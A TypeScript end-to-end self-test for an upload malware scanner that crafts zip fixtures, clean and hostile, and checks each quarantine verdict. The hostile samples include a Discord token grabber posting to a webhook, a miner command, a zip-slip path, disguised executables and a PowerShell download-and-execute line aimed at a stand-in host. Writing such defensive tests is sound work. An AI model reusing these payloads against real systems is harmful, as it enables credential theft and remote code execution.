// End-to-end scanner self-test: builds sample uploads (clean and hostile),
// queues them, runs the real worker once, and checks each verdict.
//   npm run scanner:selftest
import "dotenv/config";
import { execFileSync } from "node:child_process";
import { createHash } from "node:crypto";
import { writeFile } from "node:fs/promises";
import path from "node:path";
import { crc32 } from "node:zlib";
import { db } from "../src/lib/db";
import { SCAN_STEPS } from "../src/lib/domain";
import { ensureStorage, QUARANTINE_DIR, storageKey } from "../src/lib/storage";

/** Minimal STORE-only zip writer (lets us craft hostile entries like ../ paths). */
function zip(entries: { name: string; data: Buffer | string }[]) {
  const locals: Buffer[] = [];
  const centrals: Buffer[] = [];
  let offset = 0;
  for (const e of entries) {
    const data = Buffer.isBuffer(e.data) ? e.data : Buffer.from(e.data);
    const name = Buffer.from(e.name);
    const crc = crc32(data);
    const lh = Buffer.alloc(30);
    lh.writeUInt32LE(0x04034b50, 0); lh.writeUInt16LE(20, 4); lh.writeUInt32LE(crc, 14);
    lh.writeUInt32LE(data.length, 18); lh.writeUInt32LE(data.length, 22); lh.writeUInt16LE(name.length, 26);
    const ch = Buffer.alloc(46);
    ch.writeUInt32LE(0x02014b50, 0); ch.writeUInt16LE(20, 4); ch.writeUInt16LE(20, 6); ch.writeUInt32LE(crc, 16);
    ch.writeUInt32LE(data.length, 20); ch.writeUInt32LE(data.length, 24); ch.writeUInt16LE(name.length, 28);
    ch.writeUInt32LE(offset, 42);
    locals.push(lh, name, data);
    centrals.push(ch, name);
    offset += 30 + name.length + data.length;
  }
  const cd = Buffer.concat(centrals);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0); end.writeUInt16LE(entries.length, 8); end.writeUInt16LE(entries.length, 10);
  end.writeUInt32LE(cd.length, 12); end.writeUInt32LE(offset, 16);
  return Buffer.concat([...locals, cd, end]);
}

const fakePE = Buffer.concat([Buffer.from("MZ"), Buffer.alloc(200)]);

// Strings are split so this source file itself doesn't trip AV/YARA.
const j = (...p: string[]) => p.join("");
const CASES: { name: string; file: string; data: Buffer; expect: string }[] = [
  {
    name: "clean html game",
    file: "starfall.zip",
    data: zip([
      { name: "index.html", data: "<!doctype html><canvas id=c></canvas><script src=game.js></script>" },
      { name: "game.js", data: "const c=document.getElementById('c');requestAnimationFrame(function loop(){requestAnimationFrame(loop)});" },
      { name: "Starfall.exe", data: fakePE },
    ]),
    expect: "CLEAN",
  },
  {
    name: "discord token grabber",
    file: "free-nitro-game.zip",
    data: zip([
      { name: "index.html", data: "<script src=x.js></script>" },
      { name: "x.js", data: j("const p=process.env.APPDATA+'\\\\discord\\\\Local ", "Storage\\\\leveldb';", "fetch('https://discord.com/api/", "webhooks/123456789012345678/abc',{method:'POST'})") },
    ]),
    expect: "QUARANTINED",
  },
  {
    name: "crypto miner",
    file: "idle-clicker.zip",
    data: zip([{ name: "launch.bat", data: j("start miner.exe -o stra", "tum+tcp://pool.example:3333 --donate-", "level 1") }]),
    expect: "QUARANTINED",
  },
  {
    name: "zip-slip",
    file: "slip.zip",
    data: zip([{ name: "../../evil.txt", data: "pwned" }]),
    expect: "QUARANTINED",
  },
  {
    name: "disguised executable",
    file: "art-pack.zip",
    data: zip([{ name: "cover.png", data: fakePE }, { name: "readme.pdf.exe", data: fakePE }]),
    expect: "QUARANTINED",
  },
  {
    name: "powershell dropper",
    file: "setup.zip",
    data: zip([{ name: "install.ps1", data: j("IEX (New-Object Net.", "WebClient).DownloadString('http://x.example/p.ps1')") }]),
    expect: "QUARANTINED",
  },
];

async function main() {
  await ensureStorage();
  const user = await db.user.upsert({ where: { id: "selftest-user" }, update: {}, create: { id: "selftest-user", name: "Scanner selftest" } });
  const game = await db.game.upsert({
    where: { slug: "scanner-selftest" },
    update: {},
    create: { slug: "scanner-selftest", title: "Scanner selftest", ownerId: user.id },
  });
  await db.build.deleteMany({ where: { gameId: game.id } });

  // --override: simulate a site admin allowing every build with engines missing.
  // Clean files must still come out CLEAN, hostile ones must still be blocked.
  const override = process.argv.includes("--override");
  const ids: string[] = [];
  for (const c of CASES) {
    const abs = path.join(QUARANTINE_DIR, `selftest-${ids.length}.bin`);
    await writeFile(abs, c.data);
    const b = await db.build.create({
      data: {
        gameId: game.id, version: "0.0." + ids.length, fileName: c.file, sizeBytes: c.data.length,
        sha256: createHash("sha256").update(c.data).digest("hex"), storagePath: storageKey("quarantine", abs),
        uploaderId: user.id, ...(override ? { scanOverrideAt: new Date(), scanOverrideById: user.id } : {}), steps: { create: SCAN_STEPS.map((name, order) => ({ name, order })) },
      },
    });
    ids.push(b.id);
  }

  execFileSync(process.execPath, ["--import", "tsx", "scanner/worker.ts", "--once"], { stdio: "inherit" });

  let failed = 0;
  for (const [i, c] of CASES.entries()) {
    const b = await db.build.findUniqueOrThrow({ where: { id: ids[i] }, include: { findings: true } });
    // With an override, a hostile file that only the missing engines could catch
    // may end in ERROR (still locked) — but it must never be CLEAN.
    const ok = override && c.expect === "QUARANTINED" ? b.scanStatus !== "CLEAN" : b.scanStatus === c.expect;
    if (!ok) failed++;
    const rules = b.findings.filter((f) => f.severity !== "INFO").map((f) => `${f.severity}:${f.rule}`).join(", ");
    console.log(`${ok ? "PASS" : "FAIL"}  ${c.name.padEnd(24)} ${b.scanStatus.padEnd(12)} ${rules}`);
  }
  await db.game.delete({ where: { id: game.id } });
  // Leave no fixture account behind in the member list.
  await db.activity.deleteMany({ where: { actorId: user.id } });
  await db.user.delete({ where: { id: user.id } }).catch(() => {});
  await db.$disconnect();
  process.exit(failed ? 1 : 0);
}

main();
